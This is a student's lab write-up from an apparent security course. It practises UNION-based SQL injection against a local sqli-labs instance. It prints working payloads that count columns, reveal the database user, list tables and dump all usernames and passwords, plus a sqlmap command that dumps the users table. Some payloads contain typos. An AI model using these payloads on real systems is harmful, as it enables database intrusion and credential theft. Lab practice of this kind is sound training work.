Table of Contents:
* Intro
  * [Overview and Goals](#overview-and-goals)
  * [Resources](#resources)
* Technical Content
  * [Mysqld configuration on Kali](#mysqld-configuration-on-kali)
  * [Deliverables](#deliverables)
    * [1. Display the Login Name and Password For Arbitrary User](#1--display-the-login-name-and-password-for-arbitrary-user)
    * [2. Error Condition When Number of Columns are Exceeded](#2--error-condition-when-number-of-columns-are-exceeded)
    * [3. A Union Select That Displays Your Own Value for Login Name and Password](https://github.com/rune-seregina/sec335-sp26/wiki/Mod-9-%E2%80%90--SQLi-Review/_edit#3--a-union-select-that-displays-your-own-value-for-login-name-and-password)
    * [4. Another Union That Displays the MySQL User and Database](#4--another-union-that-displays-the-mysql-user-and-database)
    * [5. A Union That Dumps All the Tables In the Current Database](#5--a-union-that-dumps-all-the-tables-in-the-current-database)
    * [6. A union That Dumps All the Usernames and Passwords](https://github.com/rune-seregina/sec335-sp26/wiki/Mod-9-%E2%80%90--SQLi-Review/_edit#6--a-union-that-dumps-all-the-usernames-and-passwords)
    * [7. Figure Out How to Run SQLMap Against the Vulnerable URI](#7--figure-out-how-to-run-sqlmap-against-the-vulnerable-uri--http1270018090less-1id1)
* Conclusion
  * [Troubleshooting](#troubleshooting)
  * [Reflection](#reflection)
***
#### Overview and Goals
While I have practiced a little bit of SQL injection in SEC260, but I need to get some real practice.
***
#### Resources
* https://www.w3schools.com/sql/sql_injection.asp
* https://portswigger.net/web-security/sql-injection/union-attacks
* https://www.geeksforgeeks.org/sql/mysql-group_concat-function/
***
#### Mysqld configuration on Kali
* Luckily, mysqld was already installed
  * `sudo systemctl enable mysqld`
  * `sudo systemctl start mysqld`
  * `sudo mysql_secure_installation`
    * change root password, remove anon users, disallow root login remotely, remove test database, reload privilege tables
  * `mkdir -p ~/sec335/week9`
  * `cd ~/sec335/week9`
  * `git clone https://github.com/skyblueee/sqli-labs-php7.git`
  * `cd sqli-labs-php-7`
  * `nano sql-connections/db-creds.inc`
    * <img width="975" height="225" alt="image" src="https://github.com/user-attachments/assets/991999f8-6580-48d5-8f0a-05f3be8b6ba0" />
  * `cd /home/champuser/sec335/week9/sqli-labs-php7`
  * `php -S 127.0.0.1:8090 -t .`
* Error handling
  * <img width="975" height="748" alt="image" src="https://github.com/user-attachments/assets/f22064f3-ff10-4ff8-99e9-11da70730798" />
***
#### Deliverables
* #### 1.  Display the Login name and password for arbitrary user
  * `127.0.0.1:8090/Less-1/?id=7`
  * `SELECT * FROM users WHERE id='7' LIMIT 0,1`
  * <img width="779" height="337" alt="{288B684B-AE79-49BA-AA09-4927FCA04A0D}" src="https://github.com/user-attachments/assets/25ff9c1d-cea2-4e40-abba-132ab03f130b" />

    * This shows me that the structure of my SQL injection is in the table called users in a column "id". I found an arbitrary user in this column with the username column "batman" and password column "mob!le".
* #### 2.  Error condition when number of columns are exceeded
  * `127.0.0.1:8090/Less-1/?id=-1' union all select 1,4--+`
  * <img width="777" height="187" alt="{9AFC37E5-EB42-4577-AE02-B0E3C4604857}" src="https://github.com/user-attachments/assets/f3dac230-ed8c-46e8-8aa1-64a022fdf08b" />

    * I tested how many columns were in the table by selecting 1,2 , 1,3 , 1,4... until it gave me an error.
    * I did this using a UNION statement. A UNION statement combines multiple SQL queries into one. I utilize union statements a lot in this exercise because the website requires an input for ID, but I can further gain information to the server by giving it a nothing value (-1 in this case, which won't return anything) and then tacking on an extra command.
    * In this case the extra command was to select columns 1-4, when only columns 1-3 are valid. 
    * I always end my queries with `--+` which is for commenting out the rest of the SQL query.
* #### 3.  A Union select that displays your own value for login name and password
  * `127.0.0.1:8090/Less-1/?id=-1' union all select 1,"rune,"something"--+`
  * `SELECT * FROM users WHERE id='-1' union all select 1,"rune","something"--' LIMIT 0,1`
  * <img width="776" height="296" alt="{85FAE409-28AF-4CF5-B446-423FF3597EFA}" src="https://github.com/user-attachments/assets/4dcd5287-a7b2-4f74-9998-8ce85f2a011a" />

    * Similarly to above, I can use a union statement and change the attached SELECT statement to display my own values.
    * For the second column, instead of giving a number value, I give the string "rune" for username.
    * For the third column, instead of giving a number value, I give the string "something" for password.
* #### 4.  Another union that displays the mysql user and database
  * `127.0.0.1:8090/Less-1/?id=-1' union all select 1user(),database()--+`
  * `SELECT * FROM users WHERE id='-1' union all select 1,user(),database()--' LIMIT 0,1`
  * <img width="957" height="274" alt="image" src="https://github.com/user-attachments/assets/061f45f1-7e0b-4e94-aac7-5934af3c64a5" />

    * Now that I know I can inject my own strings into the SQL, what if I tried something more helpful such as a function?
    * I run the `user()` and `database()` functions to print the current user and database
* #### 5.  A union that dumps all the tables in the current database
  * `127.0.0.1:8090/Less-1/?id=-1' union all select 1, GROUP_CONCAT(table_name SEPERATOR ' | '), 3 FROM information_schema.tables where tab;e_schema='security'--+`
  * `SELECT * FROM users WHERE id='-1' union all select 1, GROUP_CONCAT(table_name SEPERATOR ' | '), 3 FROM information_schema.tables where tab;e_schema='security' -- LIMIT 0,1 --' LIMIT 0,1`
  * <img width="868" height="235" alt="image" src="https://github.com/user-attachments/assets/01e1eebb-dcaa-43b5-9a8c-e9847d813258" />

    * This deliverable was quite difficult because the table only has three columns. The first one was selected because id is required. So I have only two inputs to work with and need to fit my commands into two more inputs.
    * The second input, I ran a command to concatenate multiple rows into a single string in order to print all the tables. I specified that the values should be seperated with a | character.
    * My third input asked for the values in the information_schema.tables, which, unsurprisingly, is the data about the tables in the database without yet reading the values of the tables. I didn't want to print ALL the tables in the whole database, so I also specified that the table_schema should be "security", which I knew was the current table because of my past command.
* #### 6.  A union that dumps all the usernames and passwords
  * `127.0.0.1:8090/Less-1/?id=-1' union all select 1, GROUP_CONCAT(username,' | ', password), 3 FROM users --+`
  * `SELECT * FROM users WHERE id='-1' union all select 1, GROUP_CONCAT(username,' | ', password), 3 FROM users --' LIMIT 0,1`
  * <img width="807" height="246" alt="image" src="https://github.com/user-attachments/assets/5bbe3688-b1f4-48f7-a11b-ff3a19979c92" />

    * I expanded on my above command to concatenate the username and password fields using the same seperator.
    * I made sure to extract these fields from the table users, which I found using my abovr command.
    * I now have all the usernames and passwords.
* #### 7.  Figure out how to run sqlmap against the vulnerable uri:  http://127.0.0.1:8090/Less-1?id=1
  * Run this using Medium Difficulty and Intermediate Enumeration and dump the contents of the users table in the security database.
    * `sqlmap -u "http://127.0.0.1:8090/Less-1?id=1" --level=3 --risk=2 -D security -T users --dump`
  * Provide a screenshot showing the results of dumping the user's table.
    * <img width="812" height="489" alt="image" src="https://github.com/user-attachments/assets/089be559-ad75-4b07-b6f6-b5dfe94c8544" />
***
#### Troubleshooting
I honestly struggled with this quite a bit. It is difficult to find good resources on SQL injection as it's usually an evil hacker activity. The syntax can be confusing to grasp and may be different depending on the situation so this is probably the hardest concept of the class for me. My troubleshooting included working with my classmates and the professor to find solutions.
***
#### Reflection
Although it was hard, I am glad I got to get a lot more SQL practice as I am really not great at it.